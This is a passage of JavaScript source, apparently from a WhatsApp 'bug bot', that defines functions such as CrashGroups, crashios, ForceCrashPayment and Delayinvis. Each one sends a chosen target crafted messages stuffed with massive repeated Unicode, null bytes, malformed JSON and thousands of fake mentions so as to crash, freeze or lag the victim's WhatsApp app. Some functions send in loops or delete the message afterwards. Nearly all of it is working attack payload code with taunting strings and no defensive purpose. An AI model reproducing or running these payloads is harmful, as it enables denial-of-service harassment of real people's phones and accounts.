⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉Frezee Fc Dek🐦‍🔥" + "\u0000".repeat(5000) },
                                    nativeFlowMessage: {
                                        buttons: baten,
                                        messageParamsJson: "{".repeat(10000)
                                      }
                                  }
                              ]
                          }
                      }
                  }
              }
          };
       
          await conn.relayMessage(target, stxview, {
              messageId: null,
              participant: { jid: target },
              userJid: target
            }),
          await conn.relayMessage(target, stxview, {
              messageId: null,
              participant: { jid: target },
              userJid: target
            });
    }

    async function StuckBlank(target) {
      try {
        const message = {
          botInvokeMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: "33333333333333333@newsletter",
                newsletterName: "Bang Lu ganteng" + "ી".repeat(120000),
                jpegThumbnail: "",
                caption: "ꦽ".repeat(120000) + "@0".repeat(120000),
                inviteExpiration: Date.now() + 1814400000,
              },
            },
          },

          nativeFlowMessage: {
            messageParamsJson: "",
            buttons: [
              {
                name: "call_permission_request",
                buttonParamsJson: "{}",
              },
              {
                name: "galaxy_message",
                paramsJson: {
                  screen_2_OptIn_0: true,
                  screen_2_OptIn_1: true,
                  screen_1_Dropdown_0: "nullOnTop",
                  screen_1_DatePicker_1: "1028995200000",
                  screen_1_TextInput_2: "null@gmail.com",
                  screen_1_TextInput_3: "94643116",
                  screen_0_TextInput_0: "\u0000".repeat(500000),
                  screen_0_TextInput_1: "SecretDocu",
                  screen_0_Dropdown_2: "#926-Xnull",
                  screen_0_RadioButtonsGroup_3: "0_true",
                  flow_token: "AQAAAAACS5FpgQ_cAAAAAE0QI3s.",
                },
              },
            ],
          },

          contextInfo: {
            mentionedJid: ["0@s.whatsapp.net"],
            groupMentions: [
              {
                groupJid: "0@s.whatsapp.net",
                groupSubject: "#Setto-Official",
              },
            ],
          },
        };

        await conn.relayMessage(target, message, {
          userJid: target,
          participant: { jid: target },
        });

      } catch (err) {
        console.error("Error sending Setto Official:", err);
      }
    }

    async function CrashGroups(target) {
      try {
        const messsage = {
          botInvokeMessage: {
            message: {
              newsletterAdminInviteMessage: {
                newsletterJid: `777777@newsletter`,
                newsletterName: "@SettoOfficial" + "𑇂𑆵𑆴𑆿".repeat(15000),
                jpegThumbnail: "",
                caption: "SETTO GANTENG" + "𑇂𑆵𑆴𑆿".repeat(15000),
                inviteExpiration: Date.now() + 1814400000,
              },
            },
          },
          contextInfo: {
            mentionedJid: ["13135550002@s.whatsapp.net"],
            externalAdReply: {
              showAdAttribution: false,
              containsAutoReply: false,
            },
            mentionedJid: target,
            businessMessageForwardInfo: {
              businessOwnerJid: "13135550002@s.whatsapp.net"
            },
            forwardedNewsletterMessageInfo: {
              newsletterJid: "999@newsletter",
              serverMessageId: 999,
              newsletterName: "★Setto-Ganteng",
            },
            interactiveMessage: {
              messageParamsJson: ")]".repeat(10000),
              nativeFlowMessage: {},
            },
          },
        };
        await conn.relayMessage(target, messsage, {
          userJid: target,
        });
      }
      catch (err) {
        console.log(err);
      }
    }
    async function CrashPacksNew(target) {
      await conn.relayMessage(target, {
        stickerPackMessage: {
          stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
          name: "⿻⭑‌⟅ ༑ ▾ SETT KILL YOU ⿻ WOII ⿻ ▾ ༑‌⟆⭑⿻" + "ꦽ".repeat(90000),
          publisher: "Wa.me/stickerpack/null" + "\u0000".repeat(10000),
          stickers: [
            {
              fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp",
              isAnimated: false,
              emojis: ["🗿"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp",
              isAnimated: false,
              emojis: ["🩲"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp",
              isAnimated: false,
              emojis: ["😹"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp",
              isAnimated: false,
              emojis: ["🎭"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp",
              isAnimated: false,
              emojis: ["🤣"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp",
              isAnimated: false,
              emojis: ["👻"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp",
              isAnimated: false,
              emojis: ["🤑"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            },
            {
              fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp",
              isAnimated: false,
              emojis: ["😘"],
              accessibilityLabel: "Wa.me/stickerpack/@Bapaklo",
              isLottie: false,
              mimetype: "image/webp"
            }
          ],
          fileLength: "3662919",
          fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
          fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
          mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
          directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
          contextInfo: {
            remoteJid: "X",
            participant: "0@s.whatsapp.net",
            stanzaId: "1234567890ABCDEF",
            mentionedJid: ["13135559098@s.whatsapp.net"]
          },
          packDescription: "ꦽ".repeat(80000),
          mediaKeyTimestamp: "1747502082",
          trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
          thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
          thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
          thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
          thumbnailHeight: 252,
          thumbnailWidth: 252,
          imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
          stickerPackSize: "3680054",
          stickerPackOrigin: "USER_CREATED"
        }
      }, {});
    }
    async function ForceCrashPayment(target) {
      try {
        await conn.relayMessage(target, {
          requestPaymentMessage: {
            currencyCodeIso4217: 'IDR',
            requestFrom: target,
            expiryTimestamp: 0,
            amount: 1,
            contextInfo: {
              mentionedJid: Array.from({ length: 1900 }, () => `1${Math.floor(Math.random() * 10000000)}@s.whatsapp.net`),
              remoteJid: target,
              participants: target,
              forwarded: true,
              forwardingScore: 9999,
              externalAdReply: {
                title: null,
                body: null,
                mimetype: 'audio/mpeg',
                caption: null,
                showAdAttribution: true,
                sourceUrl: null,
                thumbnailUrl: null
              }
            }
          }
        }, {
          quoted: null
        });

        console.log(chalk.blue.bold(`𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝙁𝙤𝙧𝙘𝙚𝙋𝙖𝙮𝙢𝙚𝙣𝙩 𝙏𝙤 ${target}`));
      } catch (error) {
      }
    }
    async function InvisibleSletterCrash(target) {
      await conn.relayMessage(target, {
        callLogMesssage: { isVideo: true, callOutcome: "REJECTED", durationSecs: "1", callType: "VOICE_CHAT", participants: [{ jid: target, callOutcome: "CONNECTED" }, { jid: "0@s.whatsapp.net", callOutcome: "CONNECTED" }]}
      }, {})
    }
    async function NullCrL(target) {
      const msg = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            messageContextInfo: {
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            },
            interactiveMessage: {
              body: {
                text: ''
              },
              footer: {
                text: '\u0000𑇂𑆵𑆴𑆿'.repeat(15000)
              },
              carouselMessage: {
                cards: [
                  {
                    header: {
                      title: "(〄) - 𝘼𝙧𝙨𝙮𝙞𝙡𝘾𝙮𝙣𝙭𝙤 𝙄𝙣 𝙔𝙤𝙪𝙧𝙚 𝙎𝙚𝙡𝙛",
                      imageMessage: {
                        url: "https://mmg.whatsapp.net/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0&mms3=true",
                        mimetype: "image/jpeg",
                        fileSha256: Buffer.from("hCWVPwWmbHO4VlRlOOkk5zhGRI8a6O2XNNEAxrFnpjY=", 'base64'),
                        fileLength: "164089",
                        height: 1,
                        width: 1,
                        mediaKey: Buffer.from("2zZ0K/gxShTu5iRuTV4j87U8gAjvaRdJY/SQ7AS1lPg=", 'base64'),
                        fileEncSha256: Buffer.from("ar7dJHDreOoUA88duATMAk/VZaZaMDKGGS6VMlTyOjA=", 'base64'),
                        directPath: "/v/t62.7118-24/11890058_680423771528047_8816685531428927749_n.enc?ccb=11-4&oh=01_Q5Aa1gEOSJuDSjQ8aFnCByBRmpMc4cTiRpFWn6Af7CA4GymkHg&oe=686B0E3F&_nc_sid=5e03e0",
                        mediaKeyTimestamp: "1749258106",
                        jpegThumbnail: Buffer.from("/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAvAAADAQEBAAAAAAAAAAAAAAABAgMEAAYBAQEBAQEAAAAAAAAAAAAAAAECAAME/9oADAMBAAIQAxAAAADzdDWO8UfmAWtPTMuiadryWmzWFHmpKGGfRKk1Mxsy23nzNDlF8endFRS4gDSRwcWVh//EACIQAAICAgICAgMAAAAAAAAAAAECABEDEiExQVEEIhBhgf/aAAgBAQABPwCBI1LLs9Sh/ZrNYVIirYiAzl2NCKrE9QJ9xzDiljUiM2wMU1URlDczUDISOjBj54MyUCCBAduC0dNevwk01omAbuFBisPPYiMtHzGNfZRGy7KI6+YgImVxPjAEsT64gQMtqeR2JiRnYjox7TFr+4lMwBmVQF4mIqRVTK1vMBOyTJixqXIcX6m9PZmTKXMB5uM9rEJqN3EdlFCHY1coe4a8QD3KNQNCZzcJliXLhM//xAAbEQACAgMBAAAAAAAAAAAAAAAAAQIQETFBIP/aAAgBAgEBPwBypyx0TZJJ1sR2sDWvP//EAB4RAAICAgIDAAAAAAAAAAAAAAABAhESMSEiMkFR/9oACAEDAQE/AIw+jdvjRCOS0ShGtkG0jrkyM6bXolT0cJJJmTtseyL8i7RVIdCxo//Z", 'base64'),
                        scansSidecar: Buffer.from("AFSng39E1ihNVcnvV5JoBszeReQ+8qVlwm2gNLbmZ/h8OqRdcad1CA==", 'base64'),
                        scanLengths: [ 5657, 38661, 12072, 27792 ]
                      },
                      hasMediaAttachment: true
                    },
                    body: {
                      text: "(〄) - setto official | just begginer" + "\u0000𑇂𑆵𑆴𑆿".repeat(15000)
                    },
                    footer: {
                      text: "package-lock.json"
                    },
                    nativeFlowMessage: {
                      messageParamsJson: "\u0003".repeat(15000)
                    }
                  }
                ]
              },
              contextInfo: {
                mentionedJid: Array.from({ length: 500 }, () => `1${Math.floor(Math.random() * 10000000)}@s.whatsapp.net`),
                participant: [target],
                isGroupMention: true,
                quotedMessage: {
                  contactMessage: {
                    displayName: "setto official",
                    vcard: 'BEGIN:VCARD\nVERSION:3.0\nFN:Admin\nEND:VCARD',
                    clientUrl: null,
                    serverUrl: null
                  }
                }
              }
            }
          }
        }
      }, { remoteJid: "0@broadcast" });

      await conn.relayMessage(target, msg.message, {
        participant: { jid: target },
        messageId: msg.key.id
      });
    }
    async function inviscall(conn, target) {
      const msg = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            interactiveResponseMessage: {
              body: {
                text: "Setto Kill You!" + "ោ".repeat(500),
                format: "DEFAULT"
              },
              nativeFlowResponseMessage: {
                name: "call_permission",
                paramsJson: "\r".repeat(1020000),
                version: 3
              }
            },
            contextInfo: {
              participant: { jid: target },
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from({ length: 1900 }, () =>
                  `1${Math.floor(Math.random() * 1000000)}@s.whatsapp.net`
                )
              ]
            }
          }
        }
      }, {});

      await conn.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [
          {
            tag: "meta",
            attrs: {},
            content: [
              {
                tag: "mentioned_users",
                attrs: {},
                content: [
                  {
                    tag: "to",
                    attrs: {
                      jid: target
                    },
                    content: undefined
                  }
                ]
              }
            ]
          }
        ]
      });
    }
    async function ArsyilCynxoForceAwet(...args) {
      throw new Error('Fungsi panggilan kustom dinonaktifkan karena membutuhkan API internal yang tidak diekspor oleh Kiuur Baileys.');
    }
    async function ArsyilCynxoBetaFC(...args) {
      throw new Error('Fungsi panggilan kustom dinonaktifkan karena membutuhkan API internal yang tidak diekspor oleh Kiuur Baileys.');
    }
    async function CrashXFreeze(target) {
      try {
        let bugpayment = {
          requestPaymentMessage: {
            currencyCodeIso4217: 'IDR',
            requestFrom: target,
            expiryTimestamp: 0,
            amount: 1
          },
          contextInfo: {
            mentionedJid: Array.from({ length: 1900 }, () => `1${Math.floor(Math.random() * 10000000)}@s.whatsapp.net`),
            remoteJid: target,
            forwarded: true,
            forwardingScore: 9999,
            externalAdReply: {
              title: 'papapipi!',
              body: '\u0000'.repeat(50000),
              mimetype: 'image/jpeg',
              caption: '⿻⭑‌⟅ ༑ ▾ SETTOKILL ⿻ MAMPUS⿻ ▾ ༑‌⟆⭑⿻',
              showAdAttribution: false,
              sourceUrl: 't.me/settoganteng',
              thumbnailUrl: 'https://files.catbox.moe/c7wlb0.jpg'
            }
          }
        };
        let message = await conn.relayMessage(target, bugpayment, {
          participant: { jid: target },
          quoted: fquoted
        });
        console.log(chalk.blue.bold(`𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝙁𝙤𝙧𝙘𝙚𝙋𝙖𝙮𝙢𝙚𝙣𝙩 𝙏𝙤 ${target}`));
        await conn.sendMessage(target, { delete: message.key });
      } catch (error) {
      }
    }
    async function crashios(target, mention) {
      try {
        const Node = "𑇂𑆵𑆴𑆿";
        const metaNode = [{
          tag: "meta",
          attrs: {},
          content: [{
            tag: "mentioned_users",
            attrs: {},
            content: [{ tag: "to", attrs: { jid: target } }]
          }]
        }];

        const locationMessage = {
          degreesLatitude: -9.09999262999,
          degreesLongitude: 199.99963118999,
          jpegThumbnail: null,
          name: "\u0000" + Node.repeat(15000),
          address: "\u0000" + Node.repeat(10000),
          url: `${Node.repeat(25000)}.com`
        };

        const extendMsg = {
          extendedTextMessage: {
            text: "X",
            matchedText: "",
            description: Node.repeat(25000),
            title: Node.repeat(15000),
            previewType: "NONE",
            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/OLEoNAWOTCTFRfHQNAMYmMjIUEgAcmFqKiw0xFH//Z",
            thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc",
            thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
            thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
            mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
            mediaKeyTimestamp: "1743101489",
            thumbnailHeight: 641,
            thumbnailWidth: 640,
            inviteLinkGroupTypeV2: "DEFAULT"
          }
        };

        const makeMsg = content =>
          generateWAMessageFromContent(
            target,
            { viewOnceMessage: { message: content } },
            {}
          );

        const msg1 = makeMsg({ locationMessage });
        const msg2 = makeMsg(extendMsg);
        const msg3 = makeMsg({ locationMessage });

        for (const m of [msg1, msg2, msg3]) {
          await conn.relayMessage("status@broadcast", m.message, {
            messageId: m.key.id,
            statusJidList: [target],
            additionalNodes: metaNode
          });
        }

      } catch (e) {
        console.error(e);
      }
    }

    async function Delayinvis(target, zid = true) {
      for(let z = 0; z < 75; z++) {
        let msg = generateWAMessageFromContent(target, {
          interactiveResponseMessage: {
            contextInfo: {
              mentionedJid: Array.from({ length:2000 }, (unused, y) => `6285983729${y + 1}@s.whatsapp.net`)
            },
            body: {
              text: "\u0000".repeat(200),
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{\"values\":{\"in_pin_code\":\"999999\",\"building_name\":\"saosinx\",\"landmark_area\":\"X\",\"address\":\"Yd7\",\"tower_number\":\"Y7d\",\"city\":\"chindo\",\"name\":\"d7y\",\"phone_number\":\"999999999999\",\"house_number\":\"xxx\",\"floor_number\":\"xxx\",\"state\":\"D | ${"\u0000".repeat(900000)}\"}}`,
              version: 3
            }
          }
        }, {});

        await conn.relayMessage(target, {
          groupStatusMessageV2: {
            message: msg.message
          }
        }, zid ? { messageId: msg.key.id, participant: { jid:target } } : { messageId: msg.key.id });
      }
    }

    async function Delayinvisv2(target) {
      try {
        let message = {
          ephemeralMessage: {
            message: {
              interactiveMessage: {
                header: {
                  title: "҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉